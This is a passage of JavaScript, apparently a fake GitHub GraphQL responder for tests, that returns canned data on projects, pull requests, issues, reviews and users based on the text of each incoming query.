    return { content: { data: { viewer: { projectsV2: { nodes: [{ ...one, id: 'PVT_2', number: 1, title: '終わったもの', closed: true }] } }, repositoryOwner: { projectsV2: { nodes: [one] } } } } };
  }
  if (query.includes('verticalGroupByFields')) return { content: { data: { node: { id: 'PVT_1', title: 'リリースの計画', url: 'https://github.com/orgs/example/projects/3', viewerCanUpdate: true, fields: { nodes: FIELDS }, views: { nodes: VIEWS } } } } };
  if (query.includes('items(first')) {
    const nodes = Object.keys(state.cards).map((number) => cardOf(state, number)).filter(({ content }) => content && (content.title ?? '').includes(variables.words));
    return { content: { data: { node: { items: { totalCount: nodes.length, pageInfo: { hasNextPage: false, endCursor: null }, nodes } } } } };
  }
  if (query.includes('nodes(ids')) {
    const nodes = variables.ids.map((id) => byId(state, id) ?? null).map((one) => one && { id: one.id, author: { login: one.author.login }, body: state.sources[one.id] ?? one.bodyHTML.replace(/<[^>]+>/g, '') });
    return { content: { data: { nodes } } };
  }
  if (query.includes('node(id')) {
    const found = byId(state, variables.id);
    if (found && query.includes('bodyHTML')) return { content: { data: { node: found } } };
    return found ? { content: { data: { node: { body: state.sources[variables.id] ?? found.bodyHTML.replace(/<[^>]+>/g, ''), title: found.title, headRefOid: found.headRefOid } } } } : gone('a node');
  }
  if (query.includes('issues: search(')) return { content: { data: { issues: { nodes: [...state.pulls, ...state.issues].map(({ number, title }) => ({ number, title })) } } } };
  if (query.includes('search(')) {
    const nodes = search(state, variables.words).map(counted);
    return { content: { data: { viewer, search: { issueCount: nodes.length, pageInfo: { hasNextPage: false, endCursor: null }, nodes } } } };
  }
  if (query.includes('fragment Card')) {
    const one = (i) => {
      if (`${variables[`o${i}`]}/${variables[`n${i}`]}` !== REPO) return null;
      if (`p${i}` in variables) return { pullRequest: state.pulls.find(({ number }) => number === variables[`p${i}`]) ?? null };
      return { defaultBranchRef: { name: 'main' }, pullRequests: { nodes: state.pulls.filter(({ headRefName }) => headRefName === variables[`b${i}`]) } };
    };
    const all = Object.keys(variables).filter((name) => name.startsWith('o')).map((name) => [`a${name.slice(1)}`, one(name.slice(1))]);
    return { content: { data: Object.fromEntries(all) } };
  }
  if (query.includes('a0: repository(')) {
    const one = (i) => (`${variables[`o${i}`]}/${variables[`n${i}`]}` === REPO && [...state.pulls, ...state.issues].find(({ number }) => number === variables[`i${i}`])) || null;
    const all = Object.keys(variables).filter((name) => name.startsWith('i')).map((name) => [`a${name.slice(1)}`, { issueOrPullRequest: one(name.slice(1)) }]);
    return { content: { data: Object.fromEntries(all) } };
  }
  if (`${variables.owner}/${variables.name}` !== REPO) return gone(`a Repository with the name '${variables.owner}/${variables.name}'`);
  const known = { ...place(state) };
  if (query.includes('baseRefName: $branch')) return { content: { data: { repository: { pullRequests: { nodes: state.pulls.filter(({ state, baseRefName }) => state === 'OPEN' && baseRefName === variables.branch).map(({ number }) => ({ number })) } } } } };
  if (query.includes('behindBy')) return { content: { data: { repository: { ref: { compare: { behindBy: 13 } } } } } };
  if (query.includes('pullRequests(headRefName')) {
    const nodes = state.pulls.filter(({ headRefName }) => headRefName === variables.branch);
    return { content: { data: { viewer, repository: { ...known, pullRequests: { nodes }, ...(variables.known && { pullRequest: state.pulls.find(({ number }) => number === variables.pull) ?? null }) } } } };
  }
  if (query.includes('pullRequestTemplates')) return { content: { data: { repository: { id: 'R_1', hasIssuesEnabled: true, viewerPermission: state.permission, issueTemplates: [{ name: '不具合の報告', about: '正しく動かないとき', title: '', body: '## 起きること\n\n## 手順\n' }], pullRequestTemplates: state.template ? [{ filename: 'PULL_REQUEST_TEMPLATE.md', body: state.template }] : [], refs: { nodes: state.branches.map((name) => ({ name, associatedPullRequests: { nodes: state.pulls.filter((one) => one.headRefName === name && one.state === 'OPEN').map(({ number, title }) => ({ number, title })) } })) } } } } };
  if (query.includes('viewerViewedState')) return { content: { data: { repository: { pullRequest: { files: { pageInfo: { hasNextPage: false, endCursor: null }, nodes: state.files.map(({ filename }) => ({ path: filename, viewerViewedState: state.viewed[filename] ?? 'UNVIEWED' })) } } } } } };
  if (query.includes('viewerMergeHeadlineText')) return { content: { data: { repository: { pullRequest: { squashTitle: 'ログインの後に、開いていたページへ戻す (#12)', squashBody: '* 戻り先を確かめる\n\nCo-authored-by: Example Agent <agent@example.com>', mergeTitle: 'Merge pull request #12 from example/fix/login', mergeBody: 'ログインの後に、開いていたページへ戻す' } } } } };
  if (query.includes('assignableUsers')) {
    const has = ({ name = '', login = '', slug = '' }) => `${name}${login}${slug}`.includes(variables.words);
    const rows = (all) => ({ totalCount: all.length, nodes: all });
    const people = ['example-aoi', 'example-haru', 'example-mio'].map((login) => ({ ...user(login), name: login.replace('example-', '') })).filter(has);
    return { content: { data: { repository: { ...(variables.labels && { labels: rows(LABELS.filter(has)) }), ...(variables.people && { assignableUsers: rows(people) }) }, ...(variables.teams && { organization: { teams: { nodes: [{ id: 'T_web', slug: 'web-team', name: 'Web' }].filter(has) } } }) } } };
  }
  if (query.includes('mentionableUsers')) return { content: { data: { repository: { mentionableUsers: { nodes: ['example-aoi', 'example-haru', 'example-mio'].filter((login) => login.includes(variables.words)).map((login) => ({ login, name: login.replace('example-', '') })) } } } } };
  if (query.includes('issueOrPullRequest(')) {
    const found = [...state.pulls, ...state.issues].find(({ number }) => number === variables.number);
    return found ? { content: { data: { repository: { issueOrPullRequest: found } } } } : gone(`an issue or pull request with the number of ${variables.number}`);
  }
  if (query.includes('reviews(last')) {
    const found = state.pulls.find(({ number }) => number === variables.number);
    if (!found) return gone(`a PullRequest with the number of ${variables.number}`);
    const said = (one) => ({ ...one, body: state.sources[one.id] ?? one.bodyHTML.replace(/<[^>]+>/g, ''), viewerDidAuthor: one.author.login === state.viewer, authorAssociation: one.author.__typename === 'Bot' || one.author.login === 'example-stranger' ? 'NONE' : 'MEMBER' });
    const some = (type) => found.timelineItems.nodes.filter(({ __typename }) => __typename === type).map(said);
    const lines = ({ id }) => ({ nodes: found.reviewThreads.nodes.flatMap(({ path, line, comments }) => comments.nodes.filter(({ pullRequestReview }) => pullRequestReview.id === id).map((one) => ({ path, line, originalLine: line, body: said(one).body }))) });
    return { content: { data: { repository: { pullRequest: { ...found, authorAssociation: 'MEMBER', comments: { nodes: some('IssueComment') }, reviews: { nodes: some('PullRequestReview').map((one) => ({ ...one, comments: lines(one) })) } } } } } };
  }
  if (query.includes('pullRequest(number')) {
    const found = state.pulls.find(({ number }) => number === variables.number);
    return found ? { content: { data: { viewer, repository: { ...known, pullRequest: found } } } } : gone(`a PullRequest with the number of ${variables.number}`);
  }
  if (query.includes('issue(number')) {
    const found = state.issues.find(({ number }) => number === variables.number);
    return found ? { content: { data: { viewer, repository: { id: 'R_1', viewerPermission: state.permission, issue: found } } } } : gone(`an Issue with the number of ${variables.number}`);
  }
  return { error: ['UNPROCESSABLE', 'the fake gh does not know this query'] };
}
